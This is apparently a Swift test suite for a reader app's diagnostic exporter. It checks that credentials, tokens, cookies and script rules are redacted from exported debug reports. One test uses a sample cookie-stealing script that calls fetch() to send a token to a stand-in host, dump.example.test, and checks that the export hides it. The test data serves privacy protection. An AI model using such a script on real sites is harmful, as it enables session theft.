import Foundation
import Testing
@testable import LegadoCore

struct SourceDiagnosticExportTests {
    private let classifier = SourceDiagnosticClassifier()
    private let redactor = SourceDiagnosticRedactor()
    private let date = Date(timeIntervalSince1970: 1_700_000_000)

    @Test func classifiesDiagnosticCodes() {
        #expect(classifier.category(forCode: "search.configuration") == .configuration)
        #expect(classifier.category(forCode: "detail.request") == .request)
        #expect(classifier.category(forCode: "rss.list_request.status") == .request)
        #expect(classifier.category(forCode: "toc.format") == .parse)
        #expect(classifier.category(forCode: "content.empty") == .empty)
        #expect(classifier.category(forCode: "search.cancelled") == .cancelled)
        #expect(classifier.category(forCode: "rule.malformed") == .script)
        #expect(classifier.category(forCode: "debug.cancelled") == .cancelled)
        #expect(classifier.category(forCode: "rule_missing") == .configuration)
    }

    @Test func classifiesErrors() {
        #expect(classifier.category(for: CancellationError()) == .cancelled)
        #expect(classifier.category(for: URLError(.cancelled)) == .cancelled)
        #expect(classifier.category(for: HTTPClientError.statusCode(503)) == .request)
        #expect(classifier.category(for: RuleEngineError.malformedRule(rule: "@js:", detail: "语法错误")) == .script)
        #expect(classifier.category(for: URLError(.timedOut)) == .unknown)
    }

    @Test func classifiesStepsWithoutDiagnostics() {
        let empty = SourceDebugStep(stage: .search, status: .failed, summary: "没有解析到搜索结果")
        #expect(empty.diagnosticCategory == .empty)

        let request = SourceDebugStep(
            stage: .search,
            status: .failed,
            summary: "请求失败",
            diagnostics: [.init(severity: .error, code: "search.request", message: "网络错误", rule: "")]
        )
        #expect(request.diagnosticCategory == .request)

        let cancelled = BookSourceDebugReport(
            sourceID: "x",
            keyword: "y",
            steps: [
                .init(stage: .search, status: .passed, summary: "ok"),
                .init(
                    stage: .detail,
                    status: .skipped,
                    summary: "调试已取消",
                    diagnostics: [.init(severity: .warning, code: "debug.cancelled", message: "调试已取消", rule: "")]
                )
            ]
        )
        #expect(cancelled.cancelled)
        #expect(cancelled.firstFailureCategory == .cancelled)
        #expect(!cancelled.passed)
    }

    @Test func redactsURLCredentialsAndTokens() throws {
        let user = "alice"
        let password = "pw-" + String(repeating: "7a", count: 5)
        let token = "tok_" + String(repeating: "Z9", count: 16)
        let raw = "https://" + user + ":" + password + "@debug.example.test/path?q=legado&access_token=" + token
        let url = redactor.url(raw)
        let value = try #require(URL(string: url))
        #expect(value.user == nil)
        #expect(value.password == nil)
        #expect(value.fragment == nil)
        #expect(!url.contains(user))
        #expect(!url.contains(password))
        #expect(!url.contains(token))
        #expect(url.contains("q=legado"))
        #expect(url.contains(SourceDiagnosticRedactor.urlPlaceholder))
    }

    @Test func redactsArbitraryErrorText() {
        let auth = "Bearer " + String(repeating: "Q7", count: 12)
        let cookie = "sid=" + String(repeating: "b2", count: 10)
        let password = "pass-" + String(repeating: "x8", count: 6)
        let imei = "35" + String(repeating: "7", count: 13)
        let deviceID = "dev-" + String(repeating: "9c", count: 8)
        let token = String(repeating: "k4", count: 20)
        let raw = [
            "GET https://debug.example.test/book?token=" + token + " HTTP/1.1",
            "Authorization: " + auth,
            "Cookie: " + cookie,
            "password=" + password,
            "imei=" + imei,
            "device_id=" + deviceID
        ].joined(separator: "\n")
        let text = redactor.text(raw)
        #expect(!text.contains(auth))
        #expect(!text.contains(cookie))
        #expect(!text.contains(password))
        #expect(!text.contains(imei))
        #expect(!text.contains(deviceID))
        #expect(!text.contains(token))
        #expect(!text.contains("Bearer"))
        #expect(text.contains(SourceDiagnosticRedactor.placeholder))
    }

    @Test func redactsJWTAndLongIdentifiers() {
        let jwt = ("ey" + "JhbGciOiJIUzI1NiJ9") + "." + String(repeating: "A", count: 24) + "." + String(repeating: "B", count: 24)
        let hex = String(repeating: "a1b2c3d4", count: 5)
        let text = redactor.text("凭证 \(jwt) 设备 \(hex)")
        #expect(!text.contains(jwt))
        #expect(!text.contains(hex))
    }

    @Test func hidesPrivateRulesAndContent() {
        let script = "<js>java.getCookie('sid')</js>"
        let hiddenMessage = redactor.message(script)
        #expect(hiddenMessage != script)
        #expect(!hiddenMessage.contains("getCookie"))
        #expect(redactor.rule(script) != script)

        let longRule = String(repeating: "x", count: 150)
        #expect(redactor.rule(longRule).count < longRule.count)
        #expect(redactor.rule("@CSS:li.chapter") == "@CSS:li.chapter")

        let longMessage = String(repeating: "正文", count: 300)
        #expect(redactor.message(longMessage).count < longMessage.count)
    }

    @Test func bookReportExcludesContentAndCredentials() throws {
        let password = "pw-" + String(repeating: "5f", count: 5)
        let token = String(repeating: "e1", count: 18)
        let auth = "Bearer " + String(repeating: "c3", count: 14)
        let sourceURL = "https://alice:" + password + "@debug.example.test/?access_token=" + token
        let source = BookSource(bookSourceUrl: sourceURL, bookSourceName: "调试源")
        let step = SourceDebugStep(
            stage: .content,
            status: .failed,
            summary: "请求 https://alice:" + password + "@debug.example.test/chapter?token=" + token + " 失败",
            elapsedMilliseconds: 12,
            diagnostics: [
                .init(
                    severity: .error,
                    code: "content.request",
                    message: "Authorization: \(auth)",
                    rule: "@js:java.getCookie('sid')"
                )
            ]
        )
        var report = BookSourceDebugReport(
            sourceID: source.id,
            keyword: "demo",
            steps: [step],
            elapsedMilliseconds: 42,
            contentCharacterCount: 999
        )
        report.contentPreview = "绝密正文片段不可导出"
        report.sampleBookName = "平行世界"
        report.sampleChapterTitle = "第十一章"

        let exporter = SourceDiagnosticExporter(generatedAt: date)
        let diagnostic = exporter.report(for: report, source: source)
        #expect(diagnostic.steps.count == 1)
        #expect(diagnostic.steps[0].elapsedMilliseconds == 12)
        #expect(diagnostic.steps[0].category == .request)
        #expect(diagnostic.primaryCategory == .request)
        #expect(!diagnostic.passed)
        #expect(diagnostic.kind == .bookSource)
        #expect(diagnostic.contentCharacters == 999)
        #expect(diagnostic.elapsedMilliseconds == 42)

        let json = try exporter.json(for: diagnostic)
        #expect(json.contains(SourceDiagnosticReport.schemaVersion))
        #expect(!json.contains("绝密正文片段不可导出"))
        #expect(!json.contains(password))
        #expect(!json.contains(token))
        #expect(!json.contains(auth))
        #expect(!json.contains("Bearer"))
        #expect(json.contains(SourceDiagnosticRedactor.urlPlaceholder))

        let decoded = try Self.decode(json)
        #expect(decoded.generatedAt == date)
        #expect(decoded.steps.count == 1)
        #expect(decoded.steps[0].elapsedMilliseconds == 12)
        #expect(decoded.steps[0].category == .request)

        let text = exporter.text(for: diagnostic)
        #expect(!text.contains("绝密正文片段不可导出"))
        #expect(!text.contains(password))
        #expect(!text.contains(auth))
        #expect(text.contains("content.request"))
        #expect(text.contains("12 ms"))
    }

    @Test func rssReportExcludesSourceBodies() throws {
        let password = "pw-" + String(repeating: "6b", count: 5)
        let token = String(repeating: "a4", count: 18)
        let sourceURL = "https://alice:" + password + "@rss.example.test/feed?key=" + token
        var source = RssSource(sourceUrl: sourceURL, sourceName: "订阅源")
        source.ruleContent = "@js:java.getCookie('sid')"
        let report = RSSSourceDebugReport(
            sourceURL: source.sourceUrl,
            input: "分类::https://rss.example.test/feed?token=" + token,
            steps: [
                .init(
                    stage: .listParse,
                    status: .failed,
                    summary: "没有解析到文章",
                    diagnostics: [.init(severity: .error, code: "rss.list_parse.empty", message: "没有解析到文章", rule: "")]
                )
            ],
            listSource: "<html>隐藏列表源码</html>",
            contentSource: "<html>隐藏正文源码</html>",
            articles: [RssArticle(origin: "https://rss.example.test", sort: "s", title: "文章一", link: "https://rss.example.test/a")],
            contentPreview: "隐藏正文预览",
            elapsedMilliseconds: 30,
            contentCharacterCount: 6
        )

        let exporter = SourceDiagnosticExporter(generatedAt: date)
        let diagnostic = exporter.report(for: report, source: source)
        #expect(diagnostic.kind == .rssSource)
        #expect(diagnostic.primaryCategory == .empty)
        #expect(diagnostic.articleCount == 1)
        #expect(diagnostic.contentCharacters == 6)
        #expect(diagnostic.elapsedMilliseconds == 30)

        let json = try exporter.json(for: diagnostic)
        #expect(!json.contains("隐藏列表源码"))
        #expect(!json.contains("隐藏正文源码"))
        #expect(!json.contains("隐藏正文预览"))
        #expect(!json.contains(password))
        #expect(!json.contains(token))
        #expect(!json.contains("getCookie"))
        #expect(!json.contains(password))
        let text = exporter.text(for: diagnostic)
        #expect(!text.contains("隐藏列表源码"))
        #expect(!text.contains("隐藏正文源码"))
        #expect(!text.contains("隐藏正文预览"))
    }

    @Test func exportSummariesAreBoundedAndHideScript() throws {
        let script = "<js>stealCookie('sid');fetch('https://dump.example.test?token=leak')</js>"
        let longError = "解析失败：" + String(repeating: "长", count: 700)
        let report = BookSourceDebugReport(
            sourceID: "https://demo.example.test",
            keyword: String(repeating: "关", count: 600),
            steps: [
                SourceDebugStep(stage: .search, status: .failed, summary: script),
                SourceDebugStep(stage: .content, status: .failed, summary: longError)
            ]
        )
        let exporter = SourceDiagnosticExporter(generatedAt: date)
        let diagnostic = exporter.report(
            for: report,
            source: BookSource(bookSourceUrl: "https://demo.example.test", bookSourceName: "演示源")
        )

        let scriptSummary = diagnostic.steps[0].summary
        #expect(!scriptSummary.contains("stealCookie"))
        #expect(!scriptSummary.contains("<js>"))
        #expect(scriptSummary.count < 60)

        let longSummary = diagnostic.steps[1].summary
        #expect(!longSummary.contains(String(repeating: "长", count: 700)))
        #expect(longSummary.count < 500)
        #expect(diagnostic.keyword.count < 500)

        let json = try exporter.json(for: diagnostic)
        #expect(!json.contains("stealCookie"))
        #expect(!json.contains("<js>"))
        #expect(!json.contains(String(repeating: "长", count: 700)))
        #expect(!json.contains(String(repeating: "关", count: 600)))
        #expect(json.contains("\"keyword\""))
    }
    @Test func sanitizesFilenames() {
        let name = SourceDiagnosticExporter.filename(
            kind: .bookSource,
            sourceName: "a/b:c 源?",
            format: .json,
            date: date
        )
        #expect(name.hasSuffix(".json"))
        #expect(!name.contains("/"))
        #expect(!name.contains(":"))
        #expect(!name.contains("?"))
        #expect(name.contains("20231114-221320"))

        let empty = SourceDiagnosticExporter.filename(
            kind: .rssSource,
            sourceName: "   ",
            format: .text,
            date: date
        )
        #expect(empty.hasPrefix("订阅源调试-source-"))
        #expect(empty.hasSuffix(".txt"))
    }

    private static func decode(_ json: String) throws -> SourceDiagnosticReport {
        let decoder = JSONDecoder()
        decoder.dateDecodingStrategy = .iso8601
        return try decoder.decode(SourceDiagnosticReport.self, from: Data(json.utf8))
    }
}
